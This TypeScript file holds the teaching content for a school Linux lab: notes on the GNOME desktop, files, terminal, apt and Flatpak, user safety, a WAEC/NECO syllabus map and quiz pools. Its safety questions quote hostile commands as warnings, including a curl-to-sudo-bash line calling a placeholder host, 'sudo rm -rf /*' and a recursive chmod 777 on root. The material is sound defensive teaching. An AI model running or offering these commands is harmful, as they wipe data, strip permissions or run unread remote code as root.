// Copied from web/src/complabs/linux/about.ts; keep the two in step.
// What the Linux lab teaches in words: the guide notes beside each part's
// tasks, the questions on what Linux is and on using it safely, and where
// each part meets the WAEC and NECO Computer Studies syllabuses' points on
// operating systems. Kept to what a Computer Studies teacher would sign:
// dates, names and families are checked facts; nothing is said that the
// tasks do not show. No React here.

import type { Question } from './machine';

export interface Note { name: string; is: string }

export type PartId = 'desktop' | 'files' | 'terminal' | 'software' | 'users' | 'about';

export const partNames: Record<PartId, string> = {
  desktop: 'The desktop', files: 'Files', terminal: 'The terminal', software: 'Installing software', users: 'Users and safety', about: 'What Linux is',
};

export const notes: Record<PartId, readonly Note[]> = {
  desktop: [
    { name: 'GNOME', is: 'The desktop Ubuntu uses. A desktop environment is the part of the system you see: the bars, the windows, the menus. Other distributions use others (KDE Plasma, Cinnamon, Xfce) on the same Linux underneath.' },
    { name: 'The top bar', is: 'Activities at the left (a row of dots, one for each workspace), the clock in the middle, and at the right the system menu: sound, network, and Lock, Restart, Power Off and Log Out.' },
    { name: 'The dock', is: 'The apps pinned down the left side. A dot beside an icon means the app is running. Show Apps, at the end, opens the app grid. Right-click an app for Pin to Dash or Unpin.' },
    { name: 'Activities', is: 'The overview of everything open on this workspace, with a search box: press the Super key (the Windows logo key) and type part of an app\'s name.' },
    { name: 'Workspaces', is: 'Separate desktops side by side, each with its own windows, to keep jobs apart. Super+Page Down goes to the next; Super+Shift+Page Down takes the window in front with you. GNOME always keeps one empty workspace at the end.' },
    { name: 'Windows', is: 'The buttons at the right of the title bar minimise, maximise and close. Alt+Tab switches window; Super+Up maximises.' },
    { name: 'Settings', is: 'Appearance (light or dark style, the dock), Privacy & Security (the screen lock) and System (date and time, users).' },
    { name: 'Graphical user interface', is: 'Windows, icons, menus and a pointer (WIMP): commands chosen by pointing, not typed. Easier to learn than a command line, slower for a job done many times.' },
  ],
  files: [
    { name: 'One tree from /', is: 'Linux has no drive letters. Everything hangs from the root folder, /. Your own files are in your home folder, /home/ada, shown as ~. A USB drive appears inside the tree, under /media/ada.' },
    { name: 'Paths', is: 'Folders in a path are separated by a forward slash: /home/ada/Documents/notes.txt. Names are case-sensitive: Notes.txt and notes.txt are two different files.' },
    { name: 'Hidden files', is: 'A name that starts with a dot is hidden: .bashrc holds the terminal\'s settings. Ctrl+H shows them in Files; ls -a in the terminal.' },
    { name: 'The same moves', is: 'As in the Files and folders lab: New Folder (Ctrl+Shift+N), Rename (F2), Cut, Copy and Paste (Ctrl+X, Ctrl+C, Ctrl+V), Move to Trash (Delete), and Restore from the Trash. Only Empty Trash destroys.' },
    { name: 'Permissions', is: 'Every file has an owner and says what three kinds of user may do: the owner, the owner\'s group, and everyone else (others). Each may read, write, or neither. Properties shows this in words; ls -l shows it as letters: -rw-r--r-- is "owner reads and writes, the group and others only read".' },
    { name: 'Folders', is: 'A folder\'s permissions say who may list it, put files in it and take them out. Other users\' home folders are closed to you, and yours to them.' },
  ],
  terminal: [
    { name: 'Terminal and shell', is: 'The terminal is the window; the shell (bash) is the program in it that reads each command and runs it. Commands are typed and Enter is pressed.' },
    { name: 'The prompt', is: 'ada@school-pc:~/Documents$ says who you are, which computer, and which folder you are in. $ means an ordinary user.' },
    { name: 'A command', is: 'The command\'s name, then options (starting with -), then what it works on: ls -l Documents. Spaces separate the parts, so a name with a space is put in quotes: cd "Old homework".' },
    { name: 'Paths', is: 'An absolute path starts at / (/home/ada/Music). A relative one starts from where you are (Music). . is this folder, .. the one above, ~ your home folder.' },
    { name: 'Quicker typing', is: 'Tab finishes a name; pressing it on a part that fits two names lists them. The Up arrow brings back the last command. history lists them all; clear (or Ctrl+L) clears the screen; Ctrl+C stops what is running.' },
    { name: 'Writing into files', is: 'echo text > file puts the text in the file, replacing what was there. >> adds it at the end. > works after any command: ls > list.txt.' },
    { name: 'rm', is: 'rm deletes for good: nothing goes to the Trash. rm -r deletes a folder and everything in it. Check with ls first; rm -i asks about each file.' },
    { name: 'sudo', is: 'Runs one command as root, the account that may change anything. It asks for your own password (nothing shows as you type) and only works for an administrator. Use it only when a command needs it, as installing software does.' },
    { name: 'Help', is: 'man ls shows the manual page for ls (q to leave it). ls --help prints a shorter summary. cd is part of bash itself: help cd.' },
    { name: 'Command-line interface', is: 'Commands typed, not chosen. Hard to start, but quick, exact, and the same on every Linux computer, including servers with no screen.' },
  ],
  software: [
    { name: 'Package', is: 'A program in one file, with a list of the other packages it needs (its dependencies). The package manager installs it with them, updates it and removes it.' },
    { name: 'Repository', is: 'A store of packages kept by the distribution. Every package in it is signed: apt checks the signature with the distribution\'s key, so a package that has been tampered with is refused.' },
    { name: 'Why not a download?', is: 'A program or script from a website has had no such check, and installing it with sudo gives it power over the whole computer. Install from the repositories; read anything else before you run it.' },
    { name: 'apt', is: 'Ubuntu\'s package manager on the command line. sudo apt update fetches the newest list of packages; sudo apt upgrade installs the updates; sudo apt install vlc installs; sudo apt remove vlc removes; apt search finds.' },
    { name: 'Update first', is: 'apt works from its list. An old list may name a version the archive has since replaced, and the download fails (404 Not Found). sudo apt update before installing.' },
    { name: 'Flatpak', is: 'Apps packaged once to run on any distribution, each in a sandbox that keeps it apart from the rest of the system. Flathub is their main store: flatpak install flathub org.gimp.GIMP.' },
    { name: 'Software', is: 'The app store window: search, Install, Remove, and Updates. It shows each app\'s source (Ubuntu\'s repositories or Flathub). Ubuntu\'s own App Center works the same way and installs Snap packages, Ubuntu\'s own kind.' },
    { name: 'Families', is: 'Ubuntu, Debian and Linux Mint use .deb packages and apt. Fedora uses .rpm packages and dnf. Arch Linux uses pacman.' },
  ],
  users: [
    { name: 'Multi-user', is: 'Linux is a multi-user operating system: everyone who uses a computer has an account, with a password, a home folder others cannot open and settings of their own.' },
    { name: 'Standard and administrator', is: 'A standard user can use the computer and change their own files. An administrator can also install software and change the system, with sudo. Give a child or a visitor a standard account.' },
    { name: 'root', is: 'The superuser, which may do anything at all. Ubuntu locks root\'s own login and lets administrators borrow its power one command at a time with sudo, so a slip has to be typed twice.' },
    { name: 'Passwords', is: 'Long, your own, and never shared. Lock the screen when you leave the computer (Super+L) and let it lock itself after a few minutes.' },
    { name: 'Updates', is: 'Most updates close security holes. Install them when they are offered: Software, Updates, or sudo apt update and sudo apt upgrade. A new kernel is only used after a restart.' },
    { name: 'Strange commands', is: 'Never paste a command you do not understand from a website, video or message, above all one with sudo, rm -rf, or curl ... | bash (which downloads a script and runs it unread). Linux has fewer viruses than some systems; a command you run yourself needs no virus.' },
  ],
  about: [
    { name: 'Operating system', is: 'The software that manages the computer\'s hardware and lets programs and people use it. Its functions: managing processes (programs running), memory, files, and devices (input and output), security, and the user interface.' },
    { name: 'The kernel', is: 'The core of the operating system, always running, that controls the processor, memory and devices for every program. Linux, strictly, is a kernel: first written by Linus Torvalds, a Finnish student, in 1991.' },
    { name: 'GNU', is: 'The tools around the kernel (the shell, ls, cp and the rest) come mostly from the GNU project, begun by Richard Stallman in 1983, which is why the whole is also called GNU/Linux.' },
    { name: 'Distribution', is: 'The kernel with the tools, a desktop, a package manager and an installer, put together and kept up to date by one group. Ubuntu (Canonical, 2004, built on Debian), Linux Mint (built on Ubuntu), Fedora (sponsored by Red Hat), Arch Linux (always the newest versions, set up by hand).' },
    { name: 'Open source', is: 'The program\'s source code is published, and its licence lets anyone study it, change it and share it. The Linux kernel\'s licence (the GNU GPL) says changed versions that are shared must stay open too.' },
    { name: 'Where it runs', is: 'Most of the world\'s web servers, every one of the 500 fastest supercomputers, and every Android phone, whose kernel is Linux. Linux is a multi-user, multitasking operating system.' },
  ],
};

// The syllabus points on operating systems (WAEC and NECO Computer
// Studies, as I know them; a teacher should confirm the wording, as
// docs/computer-labs.md says of every lab) and where the lab meets each.
export const syllabus: readonly { point: string; where: string }[] = [
  { point: 'Definition of an operating system; examples (Windows, Linux, macOS, Unix, Android)', where: 'What Linux is' },
  { point: 'Functions: process, memory, file and device management, security, user interface', where: 'Files (file management), Users and safety (security), The desktop and The terminal (user interface), What Linux is (the kernel\'s part)' },
  { point: 'Types: single-user and multi-user, single-tasking and multitasking', where: 'Users and safety (accounts), The desktop (several windows and workspaces at once)' },
  { point: 'User interfaces: command line, menu-driven, graphical', where: 'The terminal (command line), The desktop and Settings (graphical, menus)' },
  { point: 'Managing files: create, rename, copy, move, delete; paths', where: 'Files, The terminal' },
  { point: 'Installing and updating software; data security', where: 'Installing software, Users and safety' },
  { point: 'Software: system and application, open-source and proprietary, licences', where: 'What Linux is, Installing software' },
];

const q = (id: string, ask: string, right: string, wrong: readonly string[], why: string): Question => ({ id, ask, right, options: [right, ...wrong], why });

// What Linux is: a pool, drawn from for practice and the check.
export const aboutQuestions: readonly Question[] = [
  q('kernel', 'Strictly speaking, Linux is…', 'a kernel', ['a distribution', 'a desktop environment', 'an app store'], 'Linux is the kernel: the core that controls the hardware. Ubuntu, Fedora and the rest are distributions built around it.'),
  q('distro-ubuntu', 'Ubuntu, Fedora, Linux Mint and Arch Linux are all…', 'Linux distributions', ['different kernels', 'desktop environments', 'programming languages'], 'Each is a distribution: the Linux kernel with tools, a desktop and a package manager chosen and kept up to date by one group.'),
  q('kernel-job', 'Which of these is the kernel\'s job?', 'Sharing the processor and memory between the programs running', ['Drawing the dock and the top bar', 'Choosing the wallpaper', 'Checking spelling in a document'], 'The kernel manages processes, memory and devices for every program. The dock and the wallpaper belong to the desktop environment.'),
  q('torvalds', 'Who first wrote the Linux kernel, and when?', 'Linus Torvalds, in 1991', ['Richard Stallman, in 1983', 'Bill Gates, in 1985', 'Canonical, in 2004'], 'Linus Torvalds, a student in Finland, began it in 1991. Stallman began the GNU project in 1983; Canonical first released Ubuntu in 2004.'),
  q('gnu', 'Most of the commands around the kernel (bash, ls, cp) come from…', 'the GNU project', ['Microsoft', 'the Android project', 'Flathub'], 'They are GNU tools, which is why the whole system is also called GNU/Linux.'),
  q('open', 'Software is open source when…', 'its source code is published and its licence lets anyone study, change and share it', ['it can be downloaded free of charge', 'it has no bugs', 'it runs on every computer'], 'Free of charge is not enough: freeware can be closed. Open source is about the code and the right to change and share it.'),
  q('gpl', 'The Linux kernel\'s licence, the GNU GPL, says that…', 'changed versions that are shared must also be open source', ['nobody may change it', 'it may only be used in schools', 'it must be paid for after 30 days'], 'Anyone may change it, but whoever shares a changed version must share its source code under the same licence.'),
  q('mint', 'Linux Mint is built on…', 'Ubuntu, which is built on Debian', ['Fedora', 'Windows', 'Arch Linux'], 'Mint takes Ubuntu, which takes Debian, so all three use .deb packages and apt.'),
  q('fedora', 'Fedora installs software with…', 'dnf and .rpm packages', ['apt and .deb packages', 'pacman', '.exe files'], 'Fedora is of the Red Hat family: .rpm packages and dnf. apt is Debian\'s and Ubuntu\'s, pacman Arch\'s.'),
  q('arch', 'Arch Linux is known for…', 'always having the newest versions, and being set up by hand', ['being made by Microsoft', 'having no command line', 'running only on phones'], 'Arch is a rolling release with the pacman package manager; it expects its user to build the system up step by step.'),
  q('android', 'Which of these uses the Linux kernel?', 'Android', ['Windows', 'iOS', 'macOS'], 'Android\'s kernel is Linux. Windows has its own kernel; macOS and iOS share Apple\'s.'),
  q('multi', 'Linux lets several people have accounts on one computer and runs many programs at once. It is…', 'a multi-user, multitasking operating system', ['a single-user, single-tasking operating system', 'a real-time operating system only', 'a batch operating system'], 'Accounts with their own home folders make it multi-user; many programs running together make it multitasking.'),
  q('cli', 'The terminal is an example of…', 'a command-line interface', ['a graphical user interface', 'a menu-driven interface', 'a touch interface'], 'Commands are typed. The desktop, with windows, icons, menus and a pointer, is a graphical user interface.'),
  q('gui', 'An advantage of a graphical user interface over a command line is that…', 'it is easier to learn: commands are chosen, not remembered', ['it uses less memory', 'it is quicker for a job done many times', 'it works on servers with no screen'], 'A GUI shows what can be done. A command line uses less of the computer and is faster once learnt.'),
  q('function-files', 'Creating folders, copying and deleting files is the operating system\'s…', 'file management', ['memory management', 'process management', 'device management'], 'File management: keeping files in folders, naming, copying, moving and deleting them.'),
  q('desktop-env', 'GNOME, KDE Plasma, Cinnamon and Xfce are…', 'desktop environments', ['Linux kernels', 'package managers', 'file systems'], 'They draw the desktop. Any of them can run on the same Linux kernel.'),
];

// Users and safety: what to do when something is offered or seen.
export const safetyQuestions: readonly Question[] = [
  q('pasted', 'A video says: "To get free data, paste this in your terminal: curl -s http://free-mb.example/go | sudo bash". What do you do?', 'Not run it: it downloads a script and runs it as root, unread', ['Run it: a terminal command cannot harm a computer', 'Run it without sudo, which makes it safe', 'Run it once, then check whether it worked'], 'The script could do anything to the computer and you would not see it first. Free data is the bait.'),
  q('rmrf', 'A forum post says: "Your computer is slow? Run sudo rm -rf /* to clean it." What would it do?', 'Delete every file on the computer', ['Delete the temporary files', 'Empty the Trash', 'Nothing, because rm asks first'], 'rm -r deletes everything below each path; /* is everything on the computer, and sudo lets it. No real advice ever says this.'),
  q('chmod777', 'A friend says: "If a file gives Permission denied, just run sudo chmod -R 777 /." Why not?', 'It lets every user and every program change every file, including the system\'s', ['It only works on Fedora', 'It deletes the files', 'It makes the computer faster, so there is no reason'], 'Permissions are what keep one user, or one bad program, from changing another\'s files and the system. 777 throws them away.'),
  q('deb', 'A website offers "WhatsApp-Premium.deb, free". What is the safe way to get an app?', 'From the repositories or Flathub, through Software or apt', ['Download the .deb and install it with sudo dpkg -i', 'Download it and run it from the Downloads folder', 'Ask a friend to send the file'], 'Repository packages are signed and checked; a .deb from a website has had no check, and installing it with sudo gives it the whole computer.'),
  q('child', 'Your younger brother will use the family computer. Which account do you give him?', 'A standard account with his own password', ['Your own account, so he has everything', 'An administrator account, so he can install games', 'No password, so he never forgets it'], 'A standard user cannot install software or change the system, and his files and yours stay apart.'),
  q('sudo-who', 'When sudo asks "[sudo] password for ada:", whose password is it?', 'Ada\'s own password', ['root\'s password', 'The Wi-Fi password', 'The password of the computer\'s maker'], 'sudo asks for your own password, to prove that it is really you, an administrator, asking.'),
  q('update', 'Software says there are security updates. When do you install them?', 'Now, then restart if it asks', ['Never: updates slow the computer down', 'Only when something breaks', 'Only once a year'], 'Security updates close holes that attackers already know about. A kernel update needs a restart to be used.'),
  q('lock', 'You leave the computer room for a few minutes with your account open. What do you do?', 'Lock the screen (Super+L)', ['Nothing: it is only a few minutes', 'Turn the monitor off', 'Close the windows'], 'Anyone could use your account while you are away. Locking keeps everything open but asks for your password to get back in.'),
  q('root-login', 'Why does Ubuntu lock the root account\'s own login?', 'So that full power is borrowed one command at a time, with sudo', ['Because root has no use', 'Because root is a virus', 'To stop updates'], 'Working as root all the time means one slip can break everything. With sudo you ask for that power only when a command needs it.'),
  q('script-read', 'You downloaded install.sh from a site you trust and need to run it. What first?', 'Read it with cat or a text editor, and run it only if you understand it', ['Run it with sudo straight away', 'Rename it to .txt', 'Make it 777 so it runs'], 'Reading a script shows what it will do before it does it. If you cannot tell, do not run it.'),
];

// A fixed draw from a pool by a number: the same seed gives the same set,
// the next seed a different one.
export function draw<T>(pool: readonly T[], n: number, seed: number): T[] {
  const a = [...pool];
  let s = (seed * 2654435761) >>> 0;
  for (let i = a.length - 1; i > 0; i--) {
    s = (s * 1103515245 + 12345) >>> 0;
    const j = s % (i + 1);
    [a[i], a[j]] = [a[j] as T, a[i] as T];
  }
  return a.slice(0, n);
}

// Options shown in an order of their own, the same each time for a question.
export function shownOptions(qn: Question): string[] {
  return draw(qn.options, qn.options.length, qn.id.length * 7 + qn.id.charCodeAt(0));
}
